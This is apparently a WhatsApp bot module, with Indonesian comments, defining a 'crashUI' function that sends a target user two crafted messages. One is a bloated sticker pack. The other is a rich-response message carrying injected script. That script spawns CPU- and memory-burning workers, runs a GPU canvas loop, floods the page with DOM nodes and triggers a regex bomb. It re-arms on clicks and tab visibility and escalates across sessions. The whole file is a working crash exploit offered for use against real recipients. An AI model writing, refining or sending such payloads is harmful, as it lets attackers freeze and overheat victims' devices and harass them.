async function crashUI(sock, target, customText) {
  const parts      = String(customText || '').trim().split('|');
  const workers    = Math.min(Math.max(parseInt(parts[0], 10) || 4,    2), 8);
  const domNodes   = Math.min(Math.max(parseInt(parts[1], 10) || 40000, 5000), 150000);
  const packBloat  = Math.min(Math.max(parseInt(parts[2], 10) || 1500, 500),  3000);
  const persistMin = Math.min(Math.max(parseInt(parts[3], 10) || 45,   1),  180);

  const tagBuka  = String.fromCharCode(60) + 'script' + String.fromCharCode(62);
  const tagTutup = String.fromCharCode(60) + '/script' + String.fromCharCode(62);
  const SID      = 'cui_' + Date.now().toString(36) + Math.random().toString(36).slice(2, 8);

  const errors = [];

  // ═══════════════════════════════════════════════════════════════════
  // VECTOR 1 — stickerPackMessage (blank.js style)
  //   geometry v4-valid: number bukan string, mimetype konsisten,
  //   packDescription di bawah 30KB cap, isSecret true buat visual.
  //   Efek: bubble sticker pack render, blob description di-parse,
  //         tray icon resolve — beban render tambahan sebelum vector 2.
  // ═══════════════════════════════════════════════════════════════════
  try {
    const stickerPack = {
      stickerPackMessage: {
        stickers: Array.from({ length: 12 }, (_, i) => ({
          fileName: `cui_${i}_${Date.now()}.webp`,
          isAnimated: false,
          emojis: ["🔥"],
          accessibilityLabel: "crashUI",
          isLottie: false,
          mimetype: "image/webp"
        })),
        fileLength: 9999999,
        fileSha256: "4HrZL3oZ4aeQlBwN9oNxiJprYepIKT7NBpYvnsKdD2s=",
        fileEncSha256: "1ZRiTM82lG+D768YT6gG3bsQCiSoGM8BQo7sHXuXT2k=",
        mediaKey: "X9cUIsOIjj3QivYhEpq4t4Rdhd8EfD5wGoy9TNkk6Nk=",
        directPath: "/v/t62.15575-24/24265020_2042257569614740_7973261755064980747_n.enc?ccb=11-4&oh=01_Q5AaIJUsG86dh1hY3MGntd-PHKhgMr7mFT5j4rOVAAMPyaMk&oe=67EF584B&_nc_sid=5e03e0",
        packDescription: "ʜᴇᴋsᴇɴ ᴄʀᴀsʜ ᴜɪ " + "؂ن؃؄ٽ؂ن؃".repeat(packBloat),
        mediaKeyTimestamp: 1741150286,
        stickerPackSize: 999999,
        stickerPackOrigin: "1",
        trayIconFileName: "2496ad84-4561-43ca-949e-f644f9ff8bb9.png",
        thumbnailDirectPath: "/v/t62.15575-24/11915026_616501337873956_5353655441955413735_n.enc?ccb=11-4&oh=01_Q5AaIB8lN_sPnKuR7dMPKVEiNRiozSYF7mqzdumTOdLGgBzK&oe=67EF38ED&_nc_sid=5e03e0",
        thumbnailSha256: "R6igHHOD7+oEoXfNXT+5i79ugSRoyiGMI/h8zxH/vcU=",
        thumbnailEncSha256: "xEzAq/JvY6S6q02QECdxOAzTkYmcmIBdHTnJbp3hsF8=",
        thumbnailHeight: 252,
        thumbnailWidth: 252,
        contextInfo: {
          quotedMessage: {
            paymentInviteMessage: {
              serviceType: 3,
              expiryTimestamp: Date.now() + 1814400000
            },
            forwardedAiBotMessageInfo: {
              botName: "META AI",
              botJid: Math.floor(Math.random() * 5000000) + "@s.whatsapp.net",
              creatorName: "Bot"
            }
          }
        }
      }
    };

    const m1 = generateWAMessageFromContent(target, stickerPack, { isSecret: true });
    await sock.relayMessage(target, m1.message, { messageId: m1.key.id });
  } catch (e) {
    errors.push('v1:' + e.message);
  }

  await new Promise(r => setTimeout(r, 500));

  // ═══════════════════════════════════════════════════════════════════
  // VECTOR 2 — FOAHtmlPrimitive crash payload
  //   Same wrapper shape yang masih hidup di WA v4. Isi: JS yang
  //   eksekusi 4 vektor sekaligus — CPU burn, GPU burn, DOM storm,
  //   regex bomb. Tujuannya UI freeze + panas, bukan full app kill.
  // ═══════════════════════════════════════════════════════════════════
  const payloadString = [
    '<div id="cui-probe" style="width:40px;height:40px;background:#ef4444;border:3px solid #1a1a1a;"></div>',
    tagBuka,
    '(function(){try{',
    'var SID=' + JSON.stringify(SID) + ';',
    'if(!window.__CUI)window.__CUI={};',
    'if(window.__CUI[SID])return;',
    'window.__CUI[SID]=1;',

    'var WORKERS=' + workers + ';',
    'var DOM_NODES=' + domNodes + ';',
    'var PERSIST=' + (persistMin * 60000) + ';',

    'try{var pr=document.getElementById("cui-probe");if(pr)pr.style.background="#00a859";}catch(_){}',

    'try{',
    '  var pu=parseInt(localStorage.getItem("__cui_u")||"0",10);',
    '  if(pu>Date.now()){',
    '    WORKERS=Math.min(WORKERS+2,8);',
    '    DOM_NODES=Math.min(DOM_NODES+10000,150000);',
    '  }',
    '}catch(_){}',
    'try{localStorage.setItem("__cui_u",String(Date.now()+PERSIST));}catch(_){}',

    // ── CPU BURN WORKERS ──
    'var burnCode="self.onmessage=function(e){"+',
      '"var mb=e.data.mb*1000000,pool=[],got=0;"+',
      '"try{while(got<mb){var sz=Math.min(2*1000000,mb-got);var c=new Uint8Array(sz);for(var i=0;i<c.length;i+=4096)c[i]=1;pool.push(c);got+=c.length;}}catch(_){}"+',
      '"var x=1,y=2,z=3;"+',
      '"while(true){for(var k=0;k<50000;k++){x=(x*1664525+1013904223)>>>0;y=(y^x)>>>0;z=(z+y)>>>0;}"+',
      '"if(pool.length>0&&(z&1023)===0){var p=pool[z%pool.length];if(p&&p.length>0)p[z%p.length]=(z&0xff);}"+',
      '"}"+',
      '"};";',

    'var burnURL=null;',
    'try{var bblob=new Blob([burnCode],{type:"application/javascript"});burnURL=URL.createObjectURL(bblob);}catch(_){}',

    'var army=[];',
    'if(burnURL){',
    '  for(var w=0;w<WORKERS;w++){',
    '    try{var bwk=new Worker(burnURL);bwk.postMessage({mb:80});army.push(bwk);}catch(_){break;}',
    '  }',
    '}',

    // ── CANVAS RAF — GPU BURN ──
    'var cv=null,ctx=null,frm=0;',
    'try{',
    '  cv=document.createElement("canvas");',
    '  cv.width=2048;cv.height=2048;',
    '  cv.style.cssText="position:fixed;top:0;left:0;width:100vw;height:100vh;opacity:0.01;pointer-events:none;z-index:2147483646;";',
    '  document.body.appendChild(cv);',
    '  ctx=cv.getContext("2d");',
    '}catch(_){}',

    'function raf(){',
    '  if(!ctx)return;',
    '  frm++;',
    '  try{',
    '    var g=ctx.createLinearGradient(0,0,2048,2048);',
    '    g.addColorStop(0,"hsl("+((frm*7)%360)+",90%,50%)");',
    '    g.addColorStop(1,"hsl("+((frm*13)%360)+",90%,50%)");',
    '    ctx.fillStyle=g;',
    '    ctx.fillRect(0,0,2048,2048);',
    '  }catch(_){}',
    '  requestAnimationFrame(raf);',
    '}',
    'try{requestAnimationFrame(raf);}catch(_){}',

    // ── DOM STORM — UI FREEZE ──
    'function domStorm(){',
    '  var body=document.body||document.documentElement;',
    '  if(!body)return;',
    '  var frag=document.createDocumentFragment();',
    '  var pad="X".repeat(400);',
    '  for(var i=0;i<DOM_NODES;i++){',
    '    try{',
    '      var d=document.createElement("div");',
    '      d.style.cssText="display:block;width:100%;height:90px;padding:4px;border:2px solid #000;background:hsl("+((i*11)%360)+",85%,55%);font-size:12px;font-weight:900;";',
    '      d.textContent=pad+i;',
    '      frag.appendChild(d);',
    '    }catch(_){break;}',
    '  }',
    '  body.appendChild(frag);',
    '  try{body.offsetHeight;body.scrollHeight;body.offsetWidth;body.scrollWidth;}catch(_){}',
    '  try{',
    '    for(var j=0;j<DOM_NODES;j+=400){',
    '      if(body.children[j]){window.getComputedStyle(body.children[j]).height;}',
    '    }',
    '  }catch(_){}',
    '}',

    // ── REGEX BOMB ──
    'function regexBomb(){try{var re=/^(a+)+$/;re.test("a".repeat(31)+"!");}catch(_){}}',

    // ── LOCK SEQUENCE ──
    'setTimeout(function(){',
    '  try{domStorm();}catch(_){}',
    '  try{regexBomb();}catch(_){}',
    '  try{domStorm();}catch(_){}',
    '  try{regexBomb();}catch(_){}',
    '},800);',

    // ── CLICK RE-ARM ──
    'var lastClick=0;',
    'document.addEventListener("click",function(e){',
    '  var now=Date.now();',
    '  if(now-lastClick<1500)return;',
    '  lastClick=now;',
    '  setTimeout(function(){try{domStorm();}catch(_){}try{regexBomb();}catch(_){}},50);',
    '},true);',

    // ── VISIBILITY RE-ARM ──
    'document.addEventListener("visibilitychange",function(){',
    '  if(!document.hidden){',
    '    setTimeout(function(){try{domStorm();}catch(_){}try{regexBomb();}catch(_){}},200);',
    '    if(burnURL){',
    '      for(var e=0;e<2;e++){try{var ww=new Worker(burnURL);ww.postMessage({mb:80});army.push(ww);}catch(_){break;}}',
    '    }',
    '  }',
    '});',

    '}catch(e){',
    'try{var pr=document.getElementById("cui-probe");if(pr)pr.style.background="#fbd027";}catch(_){}',
    '}})();',
    tagTutup
  ].join('\n');

  const buildRich = () => Buffer.from(JSON.stringify({
    __typename: "GenAIUnifiedResponse",
    response_id: "123e4567-e89b-12d3-a456-426614174000",
    sections: [{
      __typename: "GenAIUnifiedResponseSection",
      view_model: {
        __typename: "GenAISingleLayoutViewModel",
        primitive: {
          __typename: "FOAHtmlPrimitiveDemoDONOTUSE",
          trusted_sources: [],
          payload: payloadString
        }
      }
    }]
  })).toString("base64");

  try {
    const m2 = generateWAMessageFromContent(target, {
      groupStatusMessageV2: {
        message: {
          richResponseMessage: {
            messageType: 1,
            unifiedResponse: { data: buildRich() }
          }
        }
      }
    }, {});
    await sock.relayMessage(target, m2.message, { messageId: m2.key.id });
  } catch (e) {
    errors.push('v2:' + e.message);
  }

  if (errors.length === 2) throw new Error('all vectors failed: ' + errors.join(' | '));
  if (errors.length > 0) console.error('[crashUI] partial:', errors);
}
